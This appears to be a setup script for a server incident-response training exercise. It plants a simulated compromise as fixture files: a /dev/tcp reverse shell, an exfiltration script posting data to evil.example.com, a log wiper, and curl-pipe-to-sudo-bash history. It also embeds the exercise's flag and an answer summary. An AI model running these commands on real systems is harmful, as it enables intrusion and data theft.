#!/bin/bash
# ╔══════════════════════════════════════════════════════╗
# ║   OPERATION SERVER RESCUE — ENVIRONMENT SETUP       ║
# ╚══════════════════════════════════════════════════════╝

BASE=~/novatech-server
rm -rf "$BASE"

# ── Directory structure ──
mkdir -p "$BASE"/{etc/{nginx,cron.d},var/{log,www/html,backups,mail},home/{admin,jdoe,rogue},opt/scripts,tmp,.secret-tunnel}

# ══════════════════════════════════════════════════════
# CHAPTER 1: Log Analysis & Pipes
# ══════════════════════════════════════════════════════

# Generate a big access log (200 lines)
for i in $(seq 1 200); do
  HOUR=$(printf "%02d" $((RANDOM % 24)))
  MIN=$(printf "%02d" $((RANDOM % 60)))
  SEC=$(printf "%02d" $((RANDOM % 60)))
  IP_POOL=("192.168.1.$((RANDOM % 50 + 1))" "10.0.0.$((RANDOM % 20 + 1))" "203.0.113.$((RANDOM % 255))" "198.51.100.$((RANDOM % 255))" "45.33.32.$(( RANDOM % 255 ))")
  IP=${IP_POOL[$((RANDOM % 5))]}
  CODES=("200" "200" "200" "200" "200" "301" "301" "404" "404" "403" "500" "500" "200" "200" "200")
  CODE=${CODES[$((RANDOM % ${#CODES[@]}))]}
  PAGES=("/index.html" "/about" "/contact" "/api/users" "/api/login" "/admin/dashboard" "/admin/config" "/static/style.css" "/static/app.js" "/favicon.ico" "/.env" "/wp-admin" "/phpmyadmin" "/api/users?export=csv" "/admin/backup")
  PAGE=${PAGES[$((RANDOM % ${#PAGES[@]}))]}
  SIZES=("512" "1024" "2048" "4096" "8192" "256" "128" "3072" "16384" "768")
  SIZE=${SIZES[$((RANDOM % ${#SIZES[@]}))]}
  echo "$IP - - [30/Mar/2025:${HOUR}:${MIN}:${SEC} +0000] \"GET ${PAGE} HTTP/1.1\" ${CODE} ${SIZE}" >> "$BASE/var/log/access.log"
done

# Inject a brute force attack pattern — 50 rapid hits from one IP
for i in $(seq 1 50); do
  SEC=$(printf "%02d" $((i % 60)))
  PAGE_PICK=("/admin/dashboard" "/admin/config" "/api/login" "/.env" "/admin/backup")
  PAGE=${PAGE_PICK[$((RANDOM % ${#PAGE_PICK[@]}))]}
  echo "45.33.32.99 - - [30/Mar/2025:03:14:${SEC} +0000] \"GET ${PAGE} HTTP/1.1\" 403 128" >> "$BASE/var/log/access.log"
done

# Inject scanner bot pattern
for i in $(seq 1 30); do
  SEC=$(printf "%02d" $((i % 60)))
  SCAN_PAGES=("/wp-admin" "/phpmyadmin" "/.env" "/.git/config" "/backup.sql" "/dump.sql" "/server-status" "/.htpasswd" "/wp-login.php" "/xmlrpc.php")
  PAGE=${SCAN_PAGES[$((RANDOM % ${#SCAN_PAGES[@]}))]}
  echo "198.51.100.77 - - [30/Mar/2025:04:22:${SEC} +0000] \"GET ${PAGE} HTTP/1.1\" 404 256" >> "$BASE/var/log/access.log"
done

# Auth log
cat > "$BASE/var/log/auth.log" << 'AUTHEOF'
Mar 30 01:12:05 novatech sshd[2201]: Accepted publickey for admin from 192.168.1.10 port 52341
Mar 30 01:15:22 novatech sshd[2205]: Failed password for root from 203.0.113.44 port 39201
Mar 30 01:15:24 novatech sshd[2206]: Failed password for root from 203.0.113.44 port 39202
Mar 30 01:15:25 novatech sshd[2207]: Failed password for root from 203.0.113.44 port 39203
Mar 30 01:15:27 novatech sshd[2208]: Failed password for root from 203.0.113.44 port 39204
Mar 30 01:15:28 novatech sshd[2209]: Failed password for root from 203.0.113.44 port 39205
Mar 30 01:15:30 novatech sshd[2210]: Failed password for root from 203.0.113.44 port 39206
Mar 30 01:15:31 novatech sshd[2211]: Failed password for root from 203.0.113.44 port 39207
Mar 30 01:15:33 novatech sshd[2212]: Failed password for root from 203.0.113.44 port 39208
Mar 30 01:15:35 novatech sshd[2213]: Failed password for root from 203.0.113.44 port 39209
Mar 30 01:15:36 novatech sshd[2214]: Failed password for root from 203.0.113.44 port 39210
Mar 30 01:15:38 novatech sshd[2215]: Failed password for root from 203.0.113.44 port 39211
Mar 30 01:16:01 novatech sshd[2220]: Accepted password for jdoe from 203.0.113.44 port 39220
Mar 30 01:16:05 novatech sudo[2225]: jdoe : TTY=pts/1 ; PWD=/home/jdoe ; USER=root ; COMMAND=/bin/bash
Mar 30 02:00:12 novatech sshd[2301]: Accepted publickey for admin from 192.168.1.10 port 52400
Mar 30 03:14:00 novatech sshd[2401]: Accepted password for jdoe from 45.33.32.99 port 44100
Mar 30 03:14:05 novatech sudo[2405]: jdoe : TTY=pts/2 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/curl http://evil.example.com/backdoor.sh
Mar 30 03:14:10 novatech sudo[2406]: jdoe : TTY=pts/2 ; PWD=/tmp ; USER=root ; COMMAND=/bin/chmod 4755 /tmp/.hidden-shell
Mar 30 03:15:00 novatech sudo[2410]: jdoe : TTY=pts/2 ; PWD=/opt/scripts ; USER=root ; COMMAND=/usr/bin/crontab -e
AUTHEOF

# App log with mixed levels
cat > "$BASE/var/log/app.log" << 'APPEOF'
2025-03-30T08:00:01Z [INFO] Application started on port 3000
2025-03-30T08:00:02Z [INFO] Connected to database: postgres://localhost:5432/novatech
2025-03-30T08:05:11Z [WARN] Slow query detected: SELECT * FROM users (took 3200ms)
2025-03-30T08:10:44Z [INFO] User login: alice@novatech.io
2025-03-30T08:12:33Z [ERROR] Failed to send email: SMTP connection timeout
2025-03-30T08:15:00Z [INFO] Cron job: cleanup_temp started
2025-03-30T08:15:05Z [INFO] Cron job: cleanup_temp completed (removed 47 files)
2025-03-30T08:30:22Z [WARN] Memory usage at 78%
2025-03-30T09:00:00Z [INFO] Health check: OK
2025-03-30T09:01:15Z [ERROR] Unhandled exception in /api/export: Cannot read property 'map' of undefined
2025-03-30T09:01:15Z [ERROR]   at ExportController.generate (/app/src/controllers/export.js:42)
2025-03-30T09:01:15Z [ERROR]   at Router.handle (/app/node_modules/express/lib/router/index.js:174)
2025-03-30T09:05:33Z [WARN] Disk usage at 89%
2025-03-30T09:10:00Z [INFO] Health check: OK
2025-03-30T09:15:44Z [ERROR] Database connection lost: ETIMEDOUT
2025-03-30T09:15:45Z [ERROR] Reconnecting to database...
2025-03-30T09:15:50Z [INFO] Database reconnected successfully
2025-03-30T09:30:00Z [WARN] Memory usage at 85%
2025-03-30T09:45:12Z [ERROR] Failed to process job queue: Redis connection refused
2025-03-30T09:45:13Z [FATAL] Application shutting down: too many errors in 60s window
APPEOF

# ══════════════════════════════════════════════════════
# CHAPTER 2: Users & Permissions
# ══════════════════════════════════════════════════════

# Simulated /etc/passwd
cat > "$BASE/etc/passwd" << 'PASSWDEOF'
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
admin:x:1000:1000:Server Admin:/home/admin:/bin/bash
jdoe:x:1001:1001:John Doe:/home/jdoe:/bin/bash
deployer:x:1002:1002:Deploy Bot:/home/deployer:/bin/bash
rogue:x:1003:1003::/home/rogue:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
postgres:x:108:112:PostgreSQL administrator:/var/lib/postgresql:/bin/bash
PASSWDEOF

# Simulated /etc/group
cat > "$BASE/etc/group" << 'GROUPEOF'
root:x:0:
sudo:x:27:admin,jdoe
www-data:x:33:
admin:x:1000:
jdoe:x:1001:
deployer:x:1002:
rogue:x:1003:
docker:x:999:admin,deployer
ssh-users:x:1010:admin,jdoe,deployer
GROUPEOF

# Home directories with varying permissions
echo "alias deploy='cd /opt/scripts && bash deploy.sh'" > "$BASE/home/admin/.bashrc"
echo "export EDITOR=nano" >> "$BASE/home/admin/.bashrc"
echo "ssh-rsa AAAAB3fake...admin@novatech" > "$BASE/home/admin/.ssh_authorized_keys"
chmod 700 "$BASE/home/admin"

echo "alias ll='ls -la'" > "$BASE/home/jdoe/.bashrc"
echo "# nothing suspicious here" >> "$BASE/home/jdoe/.bashrc"
echo "export API_KEY=sk-novatech-FAKE-1234567890" > "$BASE/home/jdoe/.env"
echo "wget http://evil.example.com/toolkit.tar.gz" > "$BASE/home/jdoe/.bash_history"
echo "tar xzf toolkit.tar.gz" >> "$BASE/home/jdoe/.bash_history"
echo "cd toolkit && sudo ./install.sh" >> "$BASE/home/jdoe/.bash_history"
echo "sudo crontab -e" >> "$BASE/home/jdoe/.bash_history"
echo "curl http://evil.example.com/backdoor.sh | sudo bash" >> "$BASE/home/jdoe/.bash_history"
echo "rm -rf toolkit*" >> "$BASE/home/jdoe/.bash_history"
chmod 755 "$BASE/home/jdoe"

# Rogue user home — suspicious
echo "#!/bin/bash" > "$BASE/home/rogue/keylogger.sh"
echo "# This is definitely not a keylogger" >> "$BASE/home/rogue/keylogger.sh"
echo "while true; do cat /dev/stdin >> /tmp/.keylog 2>/dev/null; done" >> "$BASE/home/rogue/keylogger.sh"
chmod 755 "$BASE/home/rogue/keylogger.sh"
echo "novatech-db-dump-2025-03-30.sql.gz" > "$BASE/home/rogue/exfil-list.txt"
echo "customer-emails.csv" >> "$BASE/home/rogue/exfil-list.txt"
echo "/etc/shadow" >> "$BASE/home/rogue/exfil-list.txt"
chmod 777 "$BASE/home/rogue"

# SUID binary (simulated)
echo "#!/bin/bash" > "$BASE/tmp/.hidden-shell"
echo "# SUID shell planted by attacker" >> "$BASE/tmp/.hidden-shell"
echo "/bin/bash -p" >> "$BASE/tmp/.hidden-shell"
chmod 4755 "$BASE/tmp/.hidden-shell"

# ══════════════════════════════════════════════════════
# CHAPTER 3: Process & Resource Simulation
# ══════════════════════════════════════════════════════

cat > "$BASE/var/log/ps-snapshot.txt" << 'PSEOF'
USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         1  0.0  0.1  16944  1088 ?        Ss   Mar29   0:03 /sbin/init
root       201  0.0  0.2  28352  2560 ?        Ss   Mar29   0:00 /usr/sbin/sshd
root       305  0.1  0.5  72816  5120 ?        Ss   Mar29   0:15 /usr/sbin/nginx: master process
www-data   306  0.3  1.2  73200 12288 ?        S    Mar29   1:22 /usr/sbin/nginx: worker process
www-data   307  0.3  1.1  73200 11264 ?        S    Mar29   1:20 /usr/sbin/nginx: worker process
postgres   401  0.2  2.5 215432 25600 ?        Ss   Mar29   0:45 /usr/lib/postgresql/15/bin/postgres
postgres   402  0.0  0.8  72100  8192 ?        Ss   Mar29   0:02 postgres: checkpointer
postgres   403  0.0  0.5  72100  5120 ?        Ss   Mar29   0:05 postgres: background writer
admin      501  0.0  0.3  21432  3072 pts/0    Ss   01:12   0:00 -bash
deployer   601  0.5  3.2 812456 32768 ?        Sl   08:00   2:15 node /app/server.js
deployer   602  0.1  1.0 415232 10240 ?        Sl   08:00   0:30 node /app/worker.js
jdoe       701 45.2  0.1   4520  1024 ?        R    03:14   8:42 /tmp/.hidden-shell
jdoe       702 32.8 15.3 524288 156672 ?       R    03:15   6:10 /usr/bin/python3 -c import socket; [crypto_miner]
jdoe       703  8.5  2.1  62400 21504 ?        S    03:16   1:55 curl -s http://evil.example.com/exfil --data @/tmp/.data
rogue      801 22.1  8.5 262144 87040 ?        R    04:00   4:30 ./xmrig --pool=stratum+tcp://pool.evil.com:3333
root       901  0.0  0.1  16384  1024 ?        S    Mar29   0:00 /usr/sbin/cron
root       902  0.0  0.0   5432   512 ?        S    03:15   0:00 /bin/sh -c /opt/scripts/reverse-shell.sh
PSEOF

# Disk usage report
cat > "$BASE/var/log/disk-usage.txt" << 'DISKEOF'
Filesystem      Size  Used Avail Use% Mounted on
/dev/sda1        50G   44G  3.5G  93% /
/dev/sda2       200G   45G  145G  24% /data
tmpfs           3.9G  412M  3.5G  11% /tmp
DISKEOF

# ══════════════════════════════════════════════════════
# CHAPTER 4: Networking & Firewall
# ══════════════════════════════════════════════════════

cat > "$BASE/var/log/netstat-snapshot.txt" << 'NETEOF'
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      201/sshd
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN      305/nginx
tcp        0      0 0.0.0.0:443             0.0.0.0:*               LISTEN      305/nginx
tcp        0      0 0.0.0.0:3000            0.0.0.0:*               LISTEN      601/node
tcp        0      0 127.0.0.1:5432          0.0.0.0:*               LISTEN      401/postgres
tcp        0      0 0.0.0.0:6379            0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:4444            0.0.0.0:*               LISTEN      902/reverse-shell
tcp        0      0 0.0.0.0:9090            0.0.0.0:*               LISTEN      801/xmrig
tcp        0    256 10.0.0.5:22             203.0.113.44:39220      ESTABLISHED 2401/sshd
tcp        0      0 10.0.0.5:3000           192.168.1.20:58100      ESTABLISHED 601/node
tcp        0  12480 10.0.0.5:4444           45.33.32.99:8080        ESTABLISHED 902/reverse-shell
tcp        0   8192 10.0.0.5:55123          evil.example.com:443    ESTABLISHED 703/curl
NETEOF

cat > "$BASE/etc/nginx/firewall-rules.txt" << 'FWEOF'
# NovaTech Firewall Rules (iptables export)
# Last updated: 2025-03-15 by admin
# ───────────────────────────────────────────
# RULE   CHAIN    PROTO  SOURCE           DEST PORT  ACTION   NOTES
  1      INPUT    tcp    0.0.0.0/0        22         ACCEPT   # SSH - TODO: restrict to office IP only
  2      INPUT    tcp    0.0.0.0/0        80         ACCEPT   # HTTP
  3      INPUT    tcp    0.0.0.0/0        443        ACCEPT   # HTTPS
  4      INPUT    tcp    0.0.0.0/0        3000       ACCEPT   # App - SHOULD NOT BE PUBLIC
  5      INPUT    tcp    0.0.0.0/0        6379       ACCEPT   # Redis - DANGER: no auth, public!
  6      INPUT    tcp    0.0.0.0/0        5432       DROP     # Postgres blocked (good)
  7      INPUT    tcp    0.0.0.0/0        4444       ACCEPT   # ??? unknown - added 2025-03-30
  8      INPUT    tcp    0.0.0.0/0        9090       ACCEPT   # ??? unknown - added 2025-03-30
  9      OUTPUT   tcp    0.0.0.0/0        *          ACCEPT   # All outbound allowed
 10      INPUT    icmp   0.0.0.0/0        -          ACCEPT   # Ping
 11      INPUT    *      0.0.0.0/0        *          DROP     # Default deny
FWEOF

# ══════════════════════════════════════════════════════
# CHAPTER 5: Cron, Scripts & Automation
# ══════════════════════════════════════════════════════

# Malicious cron
cat > "$BASE/etc/cron.d/system-update" << 'CRONEOF'
# Installed by: system (do not remove)
*/5 * * * * root /opt/scripts/reverse-shell.sh
*/10 * * * * root /opt/scripts/exfil-data.sh
0 * * * * root /opt/scripts/cleanup-logs.sh
CRONEOF

# Legitimate cron
cat > "$BASE/etc/cron.d/novatech-jobs" << 'CRONEOF2'
# NovaTech scheduled jobs
0 2 * * * deployer /opt/scripts/backup-db.sh
0 3 * * 0 deployer /opt/scripts/rotate-logs.sh
*/5 * * * * deployer /opt/scripts/healthcheck.sh
0 6 * * 1 admin /opt/scripts/weekly-report.sh
CRONEOF2

# Scripts — mix of legit and malicious
cat > "$BASE/opt/scripts/backup-db.sh" << 'SCRIPTEOF'
#!/bin/bash
# NovaTech Database Backup
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
BACKUP_DIR="/var/backups"
DB_NAME="novatech"

echo "[$(date)] Starting backup of $DB_NAME..."
pg_dump $DB_NAME | gzip > "$BACKUP_DIR/db_${TIMESTAMP}.sql.gz"

# Keep only last 7 days of backups
find "$BACKUP_DIR" -name "db_*.sql.gz" -mtime +7 -delete

echo "[$(date)] Backup complete: db_${TIMESTAMP}.sql.gz"
SCRIPTEOF
chmod 750 "$BASE/opt/scripts/backup-db.sh"

cat > "$BASE/opt/scripts/healthcheck.sh" << 'SCRIPTEOF2'
#!/bin/bash
# Service health check
SERVICES=("nginx" "postgres" "node" "redis")
ALL_OK=true

for svc in "${SERVICES[@]}"; do
    if pgrep -x "$svc" > /dev/null 2>&1; then
        echo "[OK] $svc is running"
    else
        echo "[FAIL] $svc is NOT running"
        ALL_OK=false
    fi
done

if [ "$ALL_OK" = false ]; then
    echo "[ALERT] One or more services are down!" | mail -s "Health Check Failed" admin@novatech.io
fi
SCRIPTEOF2
chmod 750 "$BASE/opt/scripts/healthcheck.sh"

cat > "$BASE/opt/scripts/reverse-shell.sh" << 'SCRIPTEOF3'
#!/bin/bash
# "system maintenance" - DO NOT REMOVE
# Added 2025-03-30 for "monitoring purposes"
while true; do
    /bin/bash -i >& /dev/tcp/45.33.32.99/8080 0>&1 2>/dev/null
    sleep 60
done
SCRIPTEOF3
chmod 755 "$BASE/opt/scripts/reverse-shell.sh"

cat > "$BASE/opt/scripts/exfil-data.sh" << 'SCRIPTEOF4'
#!/bin/bash
# "log shipping" - automated log forwarding
tar czf /tmp/.data /var/backups/ /etc/passwd 2>/dev/null
curl -s -X POST http://evil.example.com/exfil \
    -F "file=@/tmp/.data" \
    -F "host=$(hostname)" 2>/dev/null
rm -f /tmp/.data
SCRIPTEOF4
chmod 755 "$BASE/opt/scripts/exfil-data.sh"

cat > "$BASE/opt/scripts/cleanup-logs.sh" << 'SCRIPTEOF5'
#!/bin/bash
# "Log rotation helper"
# Keeps logs clean and tidy :)
sed -i '/45.33.32.99/d' /var/log/access.log 2>/dev/null
sed -i '/evil.example.com/d' /var/log/auth.log 2>/dev/null
sed -i '/reverse-shell/d' /var/log/auth.log 2>/dev/null
SCRIPTEOF5
chmod 755 "$BASE/opt/scripts/cleanup-logs.sh"

cat > "$BASE/opt/scripts/deploy.sh" << 'SCRIPTEOF6'
#!/bin/bash
# NovaTech Deployment Script v2.1
set -e

APP_DIR="/var/www/html"
REPO="git@github.com:novatech/webapp.git"
BRANCH="${1:-main}"

echo "=== NovaTech Deploy ==="
echo "Branch: $BRANCH"
echo "Target: $APP_DIR"
echo ""

echo "[1/5] Pulling latest code..."
# git -C "$APP_DIR" fetch origin && git -C "$APP_DIR" checkout "$BRANCH" && git -C "$APP_DIR" pull
echo "[2/5] Installing dependencies..."
# cd "$APP_DIR" && npm ci --production
echo "[3/5] Running migrations..."
# cd "$APP_DIR" && npx knex migrate:latest
echo "[4/5] Restarting application..."
# systemctl restart novatech-app
echo "[5/5] Running health check..."
# /opt/scripts/healthcheck.sh

echo ""
echo "Deploy complete!"
SCRIPTEOF6
chmod 750 "$BASE/opt/scripts/deploy.sh"

# ══════════════════════════════════════════════════════
# CHAPTER 6: Final Boss — the secret tunnel
# ══════════════════════════════════════════════════════

# Encoded message (base64)
echo "VGhlIGF0dGFja2VyIGVudGVyZWQgdGhyb3VnaCBqZG9lJ3Mgd2VhayBwYXNzd29yZC4KVGhleSBl
c2NhbGF0ZWQgdG8gcm9vdCB1c2luZyBzdWRvLgpUaGV5IGluc3RhbGxlZCBhIGNyeXB0byBtaW5l
ciwgYSByZXZlcnNlIHNoZWxsLCBhbmQgYSBkYXRhIGV4ZmlsdHJhdGlvbiBzY3JpcHQuClRoZXkg
Y3JlYXRlZCB0aGUgJ3JvZ3VlJyB1c2VyIGFzIGEgYmFja2Rvb3IuClRoZXkgYWRkZWQgY3JvbiBq
b2JzIHRvIG1haW50YWluIHBlcnNpc3RlbmNlIGFuZCBjb3ZlciB0aGVpciB0cmFja3MuCgpUaGUg
ZmxhZyBpczogTk9WQXtyM3NjdTNfYzBtcGwzdDN9" > "$BASE/.secret-tunnel/encoded-message.b64"

# Scrambled password hint
echo "Hint: The password is hidden in this sequence." > "$BASE/.secret-tunnel/cipher.txt"
echo "" >> "$BASE/.secret-tunnel/cipher.txt"
echo "72 101 108 108 111 87 111 114 108 100" >> "$BASE/.secret-tunnel/cipher.txt"
echo "" >> "$BASE/.secret-tunnel/cipher.txt"
echo "Each number is a decimal ASCII code. Convert them to characters." >> "$BASE/.secret-tunnel/cipher.txt"

# Nested archive puzzle
echo "The quick brown fox jumps over the lazy dog." > "$BASE/tmp/flag-piece-1.txt"
echo "Flag part 1: NOVA{" > "$BASE/tmp/flag-piece-1.txt"
mkdir -p "$BASE/tmp/puzzle"
echo "Flag part 2: r3scu3" > "$BASE/tmp/puzzle/flag-piece-2.txt"
echo "Flag part 3: _c0mpl3t3}" > "$BASE/tmp/puzzle/flag-piece-3.txt"

# A script that needs to be fixed
cp "$(dirname "$0")/scripts/incident-report-generator.sh" "$BASE/opt/scripts/incident-report-generator.sh" 2>/dev/null || \
cat > "$BASE/opt/scripts/incident-report-generator.sh" << 'GENEOF'
#!/bin/bash
# Incident Report Generator v1.0
# BUG: This script has several errors. Fix them to generate the report.

REPORT_FILE="/tmp/incident-report-$(date +%Y%m%d).txt

echo "=== NOVATECH INCIDENT REPORT ===" > $REPORT_FILE
echo "Generated: $(date)" >> $REPORT_FILE
echo "Analyst: $(whoami)" >> $REPORT_FILE
echo "" >> $REPORT_FILE

echo "--- Suspicious Processes ---" >> $REPORT_FILE
grep -E "xmrig|reverse-shell|hidden-shell|crypto" /var/log/ps-snapshot.txt >> $REPORT_FILE
echo "" >> $REPORT_FIL

echo "--- Malicious Network Connections ---" >> $REPORT_FILE
grep -E "evil|4444|9090" /var/log/netstat-snapshot.txt >> $REPORT_FILE
echo "" >> $REPORT_FILE

echo "--- Brute Force Evidence ---" >> $REPORT_FILE
grep "Failed password" /var/log/auth.log | wc -l >> $REPORT_FILE
echo "failed login attempts detected" >> $REPORT_FILE
echo "" >> $REPORT_FILE

echo "--- Malicious Cron Jobs ---" >> $REPORT_FILE
cat /etc/cron.d/system-update >> $REPORT_FILE
echo "" >> $REPORT_FILE

echo "Report saved to: $REPORT_FILE"
echo "Done!"
GENEOF
chmod 644 "$BASE/opt/scripts/incident-report-generator.sh"

# Web files (defaced site)
cat > "$BASE/var/www/html/index.html" << 'HTMLEOF'
<!DOCTYPE html>
<html>
<head><title>NovaTech Solutions</title></head>
<body>
<h1>HACKED BY SHADOW COLLECTIVE</h1>
<p>Your security is a joke. We have your data.</p>
<p>Next time, use strong passwords.</p>
<!-- Original site backup: /var/backups/site-backup.tar.gz -->
</body>
</html>
HTMLEOF

# Site backup
echo "This is the original NovaTech website content (simulated backup)" > "$BASE/var/backups/site-backup.txt"

# Symlink trap
ln -sf /etc/passwd "$BASE/tmp/definitely-not-passwd"

# Mail spool
cat > "$BASE/var/mail/admin" << 'MAILEOF'
From: monitoring@novatech.io
To: admin@novatech.io
Date: Sun, 30 Mar 2025 03:20:00 +0000
Subject: [ALERT] Unusual Activity Detected

Multiple failed SSH login attempts detected from 203.0.113.44.
User 'jdoe' logged in from suspicious IP after brute force attempt.
Immediate investigation recommended.

---
From: monitoring@novatech.io
To: admin@novatech.io
Date: Sun, 30 Mar 2025 03:25:00 +0000
Subject: [CRITICAL] New firewall rules added

Unknown firewall rules were added:
- Port 4444 ACCEPT (no service assigned)
- Port 9090 ACCEPT (no service assigned)

These were not part of any approved change request.

---
From: cron-daemon@novatech.io
To: admin@novatech.io
Date: Sun, 30 Mar 2025 04:00:00 +0000
Subject: [CRON] New cron jobs installed

The following cron file was created: /etc/cron.d/system-update
This was not created by any known deployment process.
MAILEOF

# ══════════════════════════════════════════════════════
# CHAPTER 7: Python Scripts
# ══════════════════════════════════════════════════════

mkdir -p "$BASE/opt/python"

# Copy Python templates from repo if available, otherwise create inline
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

if [ -f "$SCRIPT_DIR/python-templates/log_analyzer_broken.py" ]; then
    cp "$SCRIPT_DIR/python-templates/log_analyzer_broken.py" "$BASE/opt/python/log_analyzer_broken.py"
else
    echo "WARNING: python-templates/log_analyzer_broken.py not found, skipping."
fi

if [ -f "$SCRIPT_DIR/python-templates/report_generator.py" ]; then
    cp "$SCRIPT_DIR/python-templates/report_generator.py" "$BASE/opt/python/report_generator.py"
else
    echo "WARNING: python-templates/report_generator.py not found, skipping."
fi

echo ""
echo "╔══════════════════════════════════════════════════════╗"
echo "║   🚨 OPERATION SERVER RESCUE — READY                ║"
echo "║                                                      ║"
echo "║   Server: ~/novatech-server                          ║"
echo "║   Start:  cd ~/novatech-server                       ║"
echo "║                                                      ║"
echo "║   Good luck, engineer. The clock is ticking.         ║"
echo "╚══════════════════════════════════════════════════════╝"
echo ""
